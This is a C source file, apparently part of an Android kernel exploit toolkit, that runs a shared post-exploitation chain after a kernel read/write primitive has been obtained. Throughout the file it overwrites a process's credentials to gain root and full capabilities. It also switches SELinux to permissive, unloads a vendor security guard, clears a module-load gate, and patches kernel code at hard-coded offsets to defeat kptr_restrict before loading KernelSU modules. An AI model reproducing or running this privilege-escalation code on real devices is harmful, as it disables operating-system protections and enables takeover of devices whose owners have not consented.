/* Scheme-agnostic post-exploitation pipeline.
 * The selected scheme supplies kernel read/write and a credential injection
 * hook; everything after that (SELinux window, vendor guards, module gate,
 * manager loading and verification hand-off) is shared here. */
#include "engine.h"

static int ksu_present(void)
{
	FILE *f = fopen("/proc/modules", "r");
	char ln[256];
	int present = 0;
	if (!f) return 0;
	while (fgets(ln, sizeof ln, f)) if (!strncmp(ln, "kernelsu", 8)) present = 1;
	fclose(f);
	return present;
}

static void hold_forever(void)
{
	for (;;) sleep(600);
}

static void emit_fail(const char *phase)
{
	ek_event(phase, "failed");
}

static int cred_mode_from_profile(void)
{
	if (g_caps_only) return CRED_CAPS_ONLY;
	if (g_fsuid_only) return CRED_FSUID_ONLY;
	return CRED_NORMAL;
}

static int load_helpers(void)
{
	const char *vp = getenv("EK_VRPATCH") ? getenv("EK_VRPATCH") : "/data/local/tmp/vrpatch.ko";
	const char *hp = getenv("EK_HDPATCH") ? getenv("EK_HDPATCH") : "/data/local/tmp/hdpatch-5.15.ko";
	static char vargs[] = "mod_core_base_off=0x180 vr_off=0x2ecc vr_cred_off=0x9fc";
	static char hargs[512];
	unsigned long kptr_rt = 0;
	int vr_ok = 0;

	if (sym_runtime("kptr_restrict", &kptr_rt)) kptr_rt = 0;
	snprintf(hargs, sizeof hargs,
		"mod_name=hooks_defend mod_core_base_off=0x180 "
		"patch_off=0x9e4 patch_off2=0x8a8 patch_off3=0xb20 "
		"expect0=0xb9000100 expect1=0x17ffffe8 "
		"expect20=0xb9000100 expect21=0x17ffffe6 "
		"expect30=0xb9000100 expect31=0x17ffffe8 "
		"insn0=0xb900011f insn1=0 "
		"kptr_addr=0x%lx", kptr_rt);
	kx_set_modargs(vargs);
	if (kx_try_module(vp) == 0) {
		vr_ok = 1;
		printf("ksu: vrpatch loaded\n");
	} else {
		printf("ksu: vrpatch failed\n");
	}
	kx_set_modargs(hargs);
	if (kx_try_module(hp) == 0)
		printf("ksu: hdpatch loaded (kptr_restrict handlers patched)\n");
	else
		printf("ksu: hdpatch failed\n");
	kx_set_modargs("allow_shell=1 bundled=1");
	return vr_ok;
}

int run_common_chain(void)
{
	const struct exploit_ops *ops = g_ctx.ops;
	struct cred_plan plan;
	unsigned long task = 0, cred = 0, init_cred = 0, root_user = 0;
	const char *ko;
	unsigned long base = 0;
	int present, rc, i, ksu_fixed = 0, vr_ok = 0;

	if (!ops) { fprintf(stderr, "no exploit scheme selected\n"); return 2; }
	{
		const char *ev = getenv("EK_EVENTS");
		if (ev && *ev) {
			int fd = open(ev, O_WRONLY | O_CREAT | O_TRUNC, 0644);
			if (fd >= 0) close(fd);
		}
	}
	printf("ksu: pid=%d uid=%d scheme=%s\n", getpid(), getuid(), ops->id);
	ek_event("prepare", "start");
	rc = ops->prepare ? ops->prepare() : 0;
	if (rc) {
		printf("ksu: prepare failed rc=%d\n", rc);
		emit_fail("prepare");
		return rc;
	}
	ek_event("prepare", "done");

	for (i = 0; i < 5; i++) {
		if (kx_find_task(&task) == 0) break;
		printf("ksu: task walk retry %d\n", i + 1);
		usleep(50000);
	}
	if (!task) {
		printf("ksu: find_task failed\n");
		emit_fail("creds");
		return 1;
	}
	printf("ksu: step task=0x%lx\n", task);
	if (kx_read64(task + T_CRED, &cred) || !cred) {
		printf("ksu: cred read failed\n");
		emit_fail("creds");
		return 1;
	}
	printf("ksu: step cred=0x%lx\n", cred);

	memset(&plan, 0, sizeof plan);
	plan.task = task;
	plan.cred = cred;
	plan.mode = cred_mode_from_profile();
	plan.caps = CAPFULL;
	plan.uid0 = g_uid0;
	plan.sec_sid = g_sec_sid;
	if (plan.mode == CRED_NORMAL) {
		if (kx_read64(S_INIT_TASK + T_CRED, &init_cred) == 0 && init_cred &&
		    kx_read64(init_cred + C_USER, &root_user) == 0 && root_user) {
			plan.use_root_user = 1;
			plan.root_user = root_user;
			plan.realuid0 = 1;
			printf("ksu: real uid=0, user=root_user(0x%lx)\n", root_user);
		} else {
			printf("ksu: root_user lookup failed, real uid stays 0x%x\n", FAKE_UID);
		}
	}
	ek_event("arm", "start");
	if (ops->arm) {
		rc = ops->arm();
		if (rc) { emit_fail("arm"); return rc; }
		ek_event("arm", "done");
	} else {
		ek_event("arm", "skipped");
	}
	ek_event("creds", "start");
	rc = ops->install_cred ? ops->install_cred(&plan) : -1;
	if (rc) {
		printf("ksu: creds failed\n");
		emit_fail("creds");
		return rc;
	}
	ek_event("creds", "done");

	ek_event("permissive", "start");
	if (kx_write_selinux(0) != 0)
		printf("ksu: permissive write failed\n");
	if (kx_oplus_guard_unload()) {
		printf("ksu: guard unload FAILED\n");
		kx_ksu_restore_enforcing();
		emit_fail("permissive");
		hold_forever();
	}
	kx_selinux_status_prewarm();
	ek_event("permissive", "done");

	present = ksu_present();
	/* Enable the persistent kprobe reader before the register-only branch too:
	 * its module-state verification reads are otherwise slow tracefs reads. */
	if (!getenv("EK_NOAUTOFAST") && ops->fast_read_enable) {
		if (ops->fast_read_enable() == 0)
			printf("ksu: fast reader enabled for the remaining writes\n");
		else
			printf("ksu: fast reader unavailable, staying on the slow path\n");
	}
	if (present) {
		printf("ksu: kernelsu already live, register-only\n");
		ek_event("gate", "skipped");
		ek_event("modules", "skipped");
		goto register_only;
	}

	ek_event("gate", "start");
	if (!getenv("EK_NOGATE")) {
		int gr = kx_gate_clear();
		if (gr < 0) {
			printf("ksu: gate did NOT open, aborting before any module load\n");
			kx_ksu_restore_enforcing();
			emit_fail("gate");
			hold_forever();
		}
		printf("ksu: gate cleared (%d slot(s))\n", gr);
	} else {
		printf("ksu: gate clear skipped (EK_NOGATE)\n");
	}
	ek_event("gate", "done");

	ek_event("modules", "start");
	ko = getenv("EK_KO") ? getenv("EK_KO") : "/data/local/tmp/ksu-rw.ko";
	kx_configure_manager_modargs(ko);
	rc = kx_try_module(ko);
	if (!getenv("EK_NOPATCH") && g_helpers) {
		vr_ok = load_helpers();
		kx_set_modargs("allow_shell=1 bundled=1");
	}
	if (rc) {
		printf("ksu: load rc=%d, trying after gate retry\n", rc);
		kx_gate_clear();
		kx_configure_manager_modargs(ko);
		rc = kx_try_module(ko);
	}
	printf("ksu: load rc=%d\n", rc);
	if (rc == 0) {
		if (kx_find_module("kernelsu", &base)) {
			printf("ksu: module base unresolved\n");
		} else {
			printf("ksu: module base=0x%lx\n", base);
			kx_ksu_print_state(base);
			kx_ksu_fix_cred(base);
			ksu_fixed = 1;
		}
	}
	if (rc == 0 && !vr_ok && getenv("EK_VRWOFF")) {
		unsigned long tpv = 0;
		if (sym_runtime("__tracepoint_sys_exit", &tpv) == 0 && tpv) {
			if (kx_write8(tpv + 0x40, 0) == 0)
				printf("ksu: vr disarmed (tp=0x%lx)\n", tpv);
			else
				printf("ksu: vr disarm FAILED\n");
		} else {
			printf("ksu: __tracepoint_sys_exit unresolved, vr left armed\n");
		}
	}
	if (rc) {
		printf("ksu: load FAILED rc=%d\n", rc);
		kx_ksu_restore_enforcing();
		emit_fail("modules");
		hold_forever();
	}
	kx_deploy_manager_ksud();
	ek_event("modules", "done");

register_only:
	if (!ksu_fixed) {
		if (kx_find_module("kernelsu", &base)) {
			printf("ksu: module not found in list\n");
		} else {
			printf("ksu: module base=0x%lx\n", base);
			kx_ksu_print_state(base);
			kx_ksu_fix_cred(base);
			ksu_fixed = 1;
		}
	}
	if (base) {
		if (getenv("EK_MGR_WRITE")) {
			unsigned long o_mgr = kx_mod_var_off("ksu_manager_appid");
			unsigned long mu = getenv("EK_MGR_UID") ? strtoul(getenv("EK_MGR_UID"), 0, 0) : 10396;
			unsigned long cur = 0;
			if (!o_mgr || kx_read64(base + o_mgr, &cur)) {
				printf("ksu: manager_appid offset unresolved, skip\n");
			} else {
				printf("ksu: manager_appid was %d\n", (int)(cur & 0xffffffff));
				if ((cur & 0xffffffffUL) != mu) {
					if (!kx_write8(base + o_mgr, (cur & ~0xffffffffUL) | mu))
						printf("ksu: manager_appid set to %lu\n", mu);
					if (!kx_read64(base + o_mgr, &cur))
						printf("ksu: manager_appid now %d\n", (int)(cur & 0xffffffff));
				}
			}
		}
		if (getenv("EK_ALLOW_WRITE")) {
			unsigned long o_shell = kx_mod_var_off("allow_shell");
			unsigned long v = 0;
			if (!o_shell || kx_read64(base + o_shell, &v)) {
				printf("ksu: allow_shell offset unresolved, skip\n");
			} else {
				printf("ksu: allow_shell word=0x%lx\n", v);
				if (!(v & 1UL)) {
					if (!kx_write8(base + o_shell, v | 1UL))
						printf("ksu: allow_shell set\n");
				}
			}
		}
	}

	if (ops->cleanup) ops->cleanup();
	if (kx_write_selinux(1) == 0)
		printf("ksu: enforcing restored\n");
	{
		unsigned long q = 0, en = 9;
		unsigned long u = (unsigned)getuid(), eu = (unsigned)geteuid(), fu = getfsuid();
		if (!kx_read64(S_SELINUX_STATE, &q)) en = q & 0xff;
		printf("ksu: done uid=%lu euid=%lu fsuid=%lu enforce=%lu\n", u, eu, fu, en);
		ek_event("verify", "done");
	}
	hold_forever();
	return 0;
}
